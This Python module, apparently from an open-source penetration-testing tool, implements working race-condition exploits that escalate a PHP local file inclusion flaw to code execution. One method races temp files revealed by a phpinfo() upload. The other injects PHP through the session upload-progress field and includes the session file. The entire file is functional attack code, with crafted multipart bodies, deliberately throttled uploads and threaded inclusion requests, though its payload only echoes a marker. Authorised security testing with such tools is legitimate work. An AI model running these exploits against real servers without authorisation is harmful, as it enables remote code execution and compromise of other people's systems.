# BTteaLFI
# Copyright (C) 2024-2025 BTtea
#
# This file is licensed under GPLv2. See LICENSE.txt for details.

import re
import socket
import threading
import time
from lib.techniques.base import BaseTechnique, Finding
from lib.target import ParsedURL
from lib.http_client import SSL_CONTEXT
from lib.logger import random_string


class RaceConditionTechnique(BaseTechnique):
    """Race condition attacks that leverage LFI for code execution.

    Requires ``--phpinfo`` to be set with the URL of a phpinfo() page.

    1. **phpinfo() temp file race**: upload a PHP payload to the phpinfo
       page; phpinfo reveals the temp file path in ``$_FILES``.  The
       target file is placed first in the multipart body so its
       ``tmp_name`` appears early in the response, then many dummy file
       uploads follow to keep the script alive while we race to include
       the temp file via LFI.

    2. **Session Upload Progress race**: PHP 5.4+ writes upload progress
       to the session file when ``session.upload_progress.enabled`` is
       On (default).  Inject PHP code via the progress-name form field
       and race to include the session file via LFI before
       ``session.upload_progress.cleanup`` removes the data.
    """

    technique_id = 'RC'
    technique_name = 'race condition'

    # phpinfo race tuning
    DUMMY_FILES = 30
    DUMMY_SIZE = 5000
    MAX_ATTEMPTS = 200
    LFI_THREADS = 15

    # session race tuning
    SESSION_MAX_ATTEMPTS = 200
    SESSION_LFI_THREADS = 15
    SESSION_UPLOAD_SIZE = 200000
    SESSION_CHUNK_SIZE = 512
    SESSION_CHUNK_DELAY = 0.005

    def test(self, parts, injection_index, http_method, param_label=None):
        param_name = param_label or f'#{injection_index + 1}*'

        if not self.config.phpinfo:
            return None

        if self.config.backend_app not in ('php', 'all'):
            return None

        phpinfo_resp = self._fetch_phpinfo()
        if not phpinfo_resp:
            self.logger.warning(
                f"cannot access phpinfo URL '{self.config.phpinfo}', "
                f"skipping race condition tests")
            return None

        self.logger.info("phpinfo URL verified, starting race condition tests")

        # Test 1: phpinfo temp file race
        msg = "testing phpinfo() LFI race condition"
        if not self._should_skip(msg):
            self.logger.info(msg)
            result = self._test_phpinfo_race(
                parts, injection_index, http_method, param_name)
            if result == 'Q':
                return 'Q'
            if isinstance(result, Finding):
                return result

        # Test 2: session upload progress race
        result = self._try_session_race(
            phpinfo_resp, parts, injection_index,
            http_method, param_name)
        if result == 'Q':
            return 'Q'
        if isinstance(result, Finding):
            return result

        return None

    def _try_session_race(self, phpinfo_resp, parts, idx,
                          http_method, param_name):
        """Check phpinfo settings and run session upload progress race."""
        # Check session.upload_progress.enabled
        enabled = self._extract_phpinfo_value(
            phpinfo_resp, 'session.upload_progress.enabled')
        if enabled and enabled.lower() in ('off', '0', ''):
            self.logger.info(
                "session.upload_progress.enabled is Off, "
                "skipping session upload progress test")
            return None

        session_path = self._extract_session_save_path(phpinfo_resp)
        if not session_path:
            # session.save_path is often empty in default configs;
            # PHP then uses the system temp directory.
            session_path = None

        # Extract configurable values from phpinfo
        cleanup = self._extract_phpinfo_value(
            phpinfo_resp, 'session.upload_progress.cleanup')
        cleanup_on = not (cleanup and cleanup.lower() in ('off', '0'))

        progress_prefix = self._extract_phpinfo_value(
            phpinfo_resp, 'session.upload_progress.prefix')
        if not progress_prefix:
            progress_prefix = 'upload_progress_'

        progress_name = self._extract_phpinfo_value(
            phpinfo_resp, 'session.upload_progress.name')
        if not progress_name:
            progress_name = 'PHP_SESSION_UPLOAD_PROGRESS'

        self.logger.debug(
            f"session settings: save_path={session_path}, "
            f"cleanup={'On' if cleanup_on else 'Off'}, "
            f"prefix={progress_prefix}, name={progress_name}")

        msg = "testing session upload progress LFI race condition"
        if self._should_skip(msg):
            return None
        self.logger.info(msg)

        # Build list of session directories to try
        if session_path:
            session_dirs = [session_path]
        else:
            # Common default session directories
            session_dirs = [
                '/tmp',
                '/var/lib/php/sessions',
                '/var/lib/php/session',
            ]
            self.logger.info(
                "session.save_path is empty, trying common defaults: "
                + ', '.join(session_dirs))

        for s_dir in session_dirs:
            result = self._test_session_race(
                parts, idx, http_method, param_name,
                s_dir, cleanup_on, progress_name)
            if result == 'Q':
                return 'Q'
            if isinstance(result, Finding):
                return result

        return None

    # ------------------------------------------------------------------
    # phpinfo race condition
    # ------------------------------------------------------------------
    def _test_phpinfo_race(self, parts, idx, http_method, param_name):
        cfg = self.config
        marker = random_string()
        php_code = f'<?php echo "{marker}"; ?>'

        parsed = ParsedURL(cfg.phpinfo)
        boundary = f'BTteaLFI{random_string()}'
        body = self._build_phpinfo_multipart(boundary, php_code)
        body_bytes = body.encode()

        uri = parsed.uri
        if parsed.query:
            uri += '?' + parsed.query

        headers = (
            f"POST {uri} HTTP/1.1\r\n"
            f"Host: {parsed.netloc}\r\n"
            f"Content-Type: multipart/form-data; boundary={boundary}\r\n"
            f"Content-Length: {len(body_bytes)}\r\n"
            f"Connection: close\r\n"
            f"\r\n"
        )
        req_bytes = headers.encode() + body_bytes

        for attempt in range(1, self.MAX_ATTEMPTS + 1):
            if attempt % 50 == 0:
                self.logger.debug(
                    f"phpinfo race: {attempt}/{self.MAX_ATTEMPTS} attempts...")

            result = self._phpinfo_race_attempt(
                parsed, req_bytes, parts, idx,
                http_method, param_name, marker)
            if result == 'Q':
                return 'Q'
            if isinstance(result, Finding):
                self.logger.info(
                    f"{http_method} parameter '{param_name}' is vulnerable to "
                    f"phpinfo() LFI race condition — remote code execution "
                    f"achieved via temp file inclusion! "
                    f"(won on attempt {attempt})", bold=True)
                return result

        self.logger.info(
            f"phpinfo race condition: failed to win the race "
            f"in {self.MAX_ATTEMPTS} attempts")
        return None

    def _phpinfo_race_attempt(self, parsed, req_bytes, parts, idx,
                               http_method, param_name, marker):
        try:
            conn = socket.create_connection(
                (parsed.domain, parsed.port),
                timeout=self.config.timeout)
            if parsed.protocol == 'https':
                conn = SSL_CONTEXT.wrap_socket(
                    conn, server_hostname=parsed.domain)
        except (OSError, socket.timeout):
            return None

        try:
            conn.sendall(req_bytes)

            # Read response chunks until we find tmp_name.
            # The target file is first in the multipart, so its
            # $_FILES entry appears early.  Many dummy files follow,
            # keeping the phpinfo script alive while we race.
            data = b''
            tmp_name = None
            while True:
                try:
                    chunk = conn.recv(8192)
                except (socket.timeout, OSError):
                    break
                if not chunk:
                    break
                data += chunk

                tmp_name = self._find_tmp_name(data)
                if tmp_name:
                    # STOP reading — TCP back-pressure keeps
                    # the phpinfo script blocked on output,
                    # which keeps the temp file alive.
                    break

            if not tmp_name:
                return None

            self.logger.debug(f"found tmp_name: {tmp_name}")

            # Fire multiple parallel LFI requests to maximise
            # the chance of hitting the race window.
            return self._parallel_lfi(
                tmp_name, parts, idx, http_method,
                param_name, marker, self.LFI_THREADS,
                'phpinfo race condition')
        except KeyboardInterrupt:
            return 'Q'
        finally:
            # Closing the phpinfo connection lets PHP clean up
            # the temp file — but we already fired LFI above.
            conn.close()

    # ------------------------------------------------------------------
    # Session Upload Progress race condition
    # ------------------------------------------------------------------
    def _test_session_race(self, parts, idx, http_method,
                           param_name, session_save_path,
                           cleanup_on, progress_name):
        cfg = self.config
        marker = random_string()
        php_code = f'<?php echo "{marker}"; ?>'

        session_id = 'bttealfi' + random_string()
        session_file = f'{session_save_path}/sess_{session_id}'

        extra = {
            'session_save_path': session_save_path,
            'progress_name': progress_name,
            'cleanup_on': cleanup_on,
        }

        self.logger.debug(f"session file target: {session_file}")

        if not cleanup_on:
            self.logger.info(
                "session.upload_progress.cleanup is Off — "
                "no race needed, session data persists")
            return self._session_no_race(
                cfg, session_id, session_file,
                progress_name, php_code,
                parts, idx, http_method, param_name, marker,
                extra)

        target = cfg.target.parsed_url
        boundary = f'BTteaLFI{random_string()}'
        upload_body = self._build_session_upload(
            boundary, php_code, progress_name)
        upload_body_bytes = upload_body.encode()

        uri = target.uri
        query = target.query.replace('*', '') if target.query else ''
        if query:
            uri += '?' + query

        cookie_line = f'PHPSESSID={session_id}'
        if cfg.target.cookie:
            cookie_line = f'{cfg.target.cookie}; {cookie_line}'

        upload_headers = (
            f"POST {uri} HTTP/1.1\r\n"
            f"Host: {target.netloc}\r\n"
            f"Cookie: {cookie_line}\r\n"
            f"Content-Type: multipart/form-data; boundary={boundary}\r\n"
            f"Content-Length: {len(upload_body_bytes)}\r\n"
            f"Connection: close\r\n"
            f"\r\n"
        )

        for attempt in range(1, self.SESSION_MAX_ATTEMPTS + 1):
            if attempt % 50 == 0:
                self.logger.debug(
                    f"session race: "
                    f"{attempt}/{self.SESSION_MAX_ATTEMPTS} attempts...")

            result = self._session_race_attempt(
                target, upload_headers.encode(), upload_body_bytes,
                session_file, parts, idx,
                http_method, param_name, marker, extra)
            if result == 'Q':
                return 'Q'
            if isinstance(result, Finding):
                self.logger.info(
                    f"{http_method} parameter '{param_name}' is vulnerable to "
                    f"session upload progress race condition — remote code "
                    f"execution achieved via session file inclusion! "
                    f"(won on attempt {attempt})", bold=True)
                return result

        self.logger.info(
            f"session upload progress race condition: failed to win "
            f"the race in {self.SESSION_MAX_ATTEMPTS} attempts")
        return None

    def _session_no_race(self, cfg, session_id, session_file,
                         progress_name, php_code,
                         parts, idx, http_method, param_name, marker,
                         extra=None):
        """When cleanup is Off, just send the upload and then include."""
        target = cfg.target.parsed_url
        boundary = f'BTteaLFI{random_string()}'
        body = self._build_session_upload(
            boundary, php_code, progress_name)
        body_bytes = body.encode()

        uri = target.uri
        query = target.query.replace('*', '') if target.query else ''
        if query:
            uri += '?' + query

        cookie_line = f'PHPSESSID={session_id}'
        if cfg.target.cookie:
            cookie_line = f'{cfg.target.cookie}; {cookie_line}'

        req = (
            f"POST {uri} HTTP/1.1\r\n"
            f"Host: {target.netloc}\r\n"
            f"Cookie: {cookie_line}\r\n"
            f"Content-Type: multipart/form-data; boundary={boundary}\r\n"
            f"Content-Length: {len(body_bytes)}\r\n"
            f"Connection: close\r\n"
            f"\r\n"
        )

        try:
            conn = socket.create_connection(
                (target.domain, target.port),
                timeout=cfg.timeout)
            if target.protocol == 'https':
                conn = SSL_CONTEXT.wrap_socket(
                    conn, server_hostname=target.domain)
            try:
                conn.sendall(req.encode() + body_bytes)
                while conn.recv(4096):
                    pass
            finally:
                conn.close()
        except (OSError, socket.timeout):
            return None

        resp, _ = self._inject_payload(
            session_file, idx, parts, http_method)
        if resp == 'Q':
            return 'Q'
        if resp and resp != '' and marker in resp.body:
            return Finding(
                http_method=http_method,
                param_name=param_name,
                technique_type='session upload progress (no cleanup)',
                payload=session_file,
                move=0,
                extra=extra,
            )
        return None

    def _session_race_attempt(self, target, header_bytes, body_bytes,
                               session_file, parts, idx,
                               http_method, param_name, marker,
                               extra=None):
        upload_started = threading.Event()
        upload_done = threading.Event()

        def upload_worker():
            try:
                conn = socket.create_connection(
                    (target.domain, target.port),
                    timeout=self.config.timeout + 10)
                if target.protocol == 'https':
                    conn = SSL_CONTEXT.wrap_socket(
                        conn, server_hostname=target.domain)
                try:
                    # Send headers immediately
                    conn.sendall(header_bytes)
                    upload_started.set()

                    # Trickle the body in small chunks to keep the
                    # upload in progress (and the session file alive)
                    for i in range(0, len(body_bytes),
                                   self.SESSION_CHUNK_SIZE):
                        end = i + self.SESSION_CHUNK_SIZE
                        conn.sendall(body_bytes[i:end])
                        time.sleep(self.SESSION_CHUNK_DELAY)

                    while True:
                        chunk = conn.recv(4096)
                        if not chunk:
                            break
                finally:
                    conn.close()
            except (OSError, socket.timeout):
                upload_started.set()
            finally:
                upload_done.set()

        t = threading.Thread(target=upload_worker, daemon=True)
        t.start()
        upload_started.wait(timeout=3)

        # Fire multiple parallel LFI requests during the upload
        try:
            result = self._parallel_lfi(
                session_file, parts, idx, http_method,
                param_name, marker, self.SESSION_LFI_THREADS,
                'session upload progress race', extra=extra)
        except KeyboardInterrupt:
            result = 'Q'

        upload_done.wait(timeout=5)
        return result

    # ------------------------------------------------------------------
    # Parallel LFI helper
    # ------------------------------------------------------------------
    def _parallel_lfi(self, payload, parts, idx, http_method,
                      param_name, marker, thread_count, technique_type,
                      extra=None):
        """Fire *thread_count* LFI requests in parallel.

        Returns a Finding if any thread sees the marker, 'Q' on
        keyboard interrupt, or None on failure.
        """
        found = threading.Event()
        result_holder = [None]
        quit_flag = threading.Event()

        def lfi_worker():
            if found.is_set() or quit_flag.is_set():
                return
            try:
                resp, _ = self._inject_payload(
                    payload, idx, parts, http_method)
                if resp == 'Q':
                    quit_flag.set()
                    return
                if resp and resp != '' and marker in resp.body:
                    result_holder[0] = Finding(
                        http_method=http_method,
                        param_name=param_name,
                        technique_type=technique_type,
                        payload=payload,
                        move=0,
                        extra=extra,
                    )
                    found.set()
            except Exception:
                pass

        threads = []
        for _ in range(thread_count):
            t = threading.Thread(target=lfi_worker, daemon=True)
            t.start()
            threads.append(t)

        for t in threads:
            t.join(timeout=self.config.timeout + 2)

        if quit_flag.is_set():
            return 'Q'
        if found.is_set():
            return result_holder[0]
        return None

    # ------------------------------------------------------------------
    # Helpers
    # ------------------------------------------------------------------
    def _fetch_phpinfo(self):
        parsed = ParsedURL(self.config.phpinfo)
        uri = parsed.uri
        if parsed.query:
            uri += '?' + parsed.query

        req = (
            f"GET {uri} HTTP/1.1\r\n"
            f"Host: {parsed.netloc}\r\n"
            f"Connection: close\r\n"
            f"\r\n"
        )
        try:
            conn = socket.create_connection(
                (parsed.domain, parsed.port),
                timeout=self.config.timeout)
            if parsed.protocol == 'https':
                conn = SSL_CONTEXT.wrap_socket(
                    conn, server_hostname=parsed.domain)
            try:
                conn.sendall(req.encode())
                data = b''
                while True:
                    chunk = conn.recv(8192)
                    if not chunk:
                        break
                    data += chunk
            finally:
                conn.close()

            text = data.decode(errors='replace')
            if ('phpinfo()' in text or 'PHP Version' in text
                    or 'PHP License' in text):
                return text
            self.logger.debug(
                "response does not appear to be phpinfo output")
            return None
        except (OSError, socket.timeout):
            return None

    def _find_tmp_name(self, data):
        text = data.decode(errors='replace')
        # HTML table: <td ...>tmp_name </td><td ...>/tmp/phpXXXXXX </td>
        match = re.search(
            r'tmp_name\s*</td>\s*<td[^>]*>\s*(\S+)\s*</td>', text)
        if match:
            return match.group(1)
        # HTML entity format (phpinfo plain-text in HTML)
        match = re.search(
            r'\[tmp_name\]\s*=&gt;\s*(\S+)', text)
        if match:
            return match.group(1)
        # Plain text format
        match = re.search(
            r'\[tmp_name\]\s*=>\s*(\S+)', text)
        if match:
            return match.group(1)
        return None

    def _extract_session_save_path(self, phpinfo_text):
        return self._extract_phpinfo_value(
            phpinfo_text, 'session.save_path')

    def _extract_phpinfo_value(self, phpinfo_text, directive):
        """Extract a PHP directive value from phpinfo HTML or text.

        phpinfo shows two columns: Local Value and Master Value.
        We prefer the Local Value (first match).
        """
        escaped = re.escape(directive)

        # HTML table format (Local Value is the first <td> after the
        # directive name cell):
        # <td class="e">directive </td><td class="v">value </td>
        match = re.search(
            escaped + r'\s*</td>\s*<td[^>]*>([^<]*)</td>',
            phpinfo_text)
        if match:
            val = match.group(1).strip()
            if val and val not in ('no value', ''):
                return val

        # Plain text format: directive => local_value => master_value
        match = re.search(
            escaped + r'\s+=>\s+(\S+)', phpinfo_text)
        if match:
            val = match.group(1).strip()
            if val and val not in ('no', 'no value'):
                return val

        return None

    def _build_phpinfo_multipart(self, boundary, php_code):
        """Build multipart body for the phpinfo upload.

        The target PHP file is placed FIRST so its ``$_FILES`` entry
        (including ``tmp_name``) appears early in the phpinfo output.
        Many dummy file uploads follow — phpinfo has to render every
        ``$_FILES`` entry, which keeps the script executing (and the
        temp file alive) while we race to include it.
        """
        parts = []

        # Target file — appears first in $_FILES output
        parts.append(
            f'--{boundary}\r\n'
            f'Content-Disposition: form-data; name="file"; '
            f'filename="payload.php"\r\n'
            f'Content-Type: application/octet-stream\r\n'
            f'\r\n'
            f'{php_code}\r\n'
        )

        # Dummy file uploads — phpinfo renders each one's name, type,
        # tmp_name, error, size in the $_FILES table, keeping the
        # script alive AFTER our target's tmp_name is already output.
        for i in range(self.DUMMY_FILES):
            junk = 'P' * self.DUMMY_SIZE
            parts.append(
                f'--{boundary}\r\n'
                f'Content-Disposition: form-data; name="pad_{i}"; '
                f'filename="pad_{i}.bin"\r\n'
                f'Content-Type: application/octet-stream\r\n'
                f'\r\n'
                f'{junk}\r\n'
            )

        parts.append(f'--{boundary}--\r\n')
        return ''.join(parts)

    def _build_session_upload(self, boundary, php_code, progress_name):
        """Build multipart body for the session upload progress attack.

        The ``progress_name`` field (default PHP_SESSION_UPLOAD_PROGRESS)
        carries the PHP payload.  Its value is written to the session
        file as: ``<prefix><value>|<serialized progress data>``.

        A large file follows to keep the upload (and thus the session
        progress data) alive as long as possible.
        """
        large_data = 'B' * self.SESSION_UPLOAD_SIZE

        parts = []

        # Progress field MUST come before the file upload
        parts.append(
            f'--{boundary}\r\n'
            f'Content-Disposition: form-data; '
            f'name="{progress_name}"\r\n'
            f'\r\n'
            f'{php_code}\r\n'
        )

        # Large file to keep the upload going
        parts.append(
            f'--{boundary}\r\n'
            f'Content-Disposition: form-data; name="file"; '
            f'filename="upload.bin"\r\n'
            f'Content-Type: application/octet-stream\r\n'
            f'\r\n'
            f'{large_data}\r\n'
        )

        parts.append(f'--{boundary}--\r\n')
        return ''.join(parts)
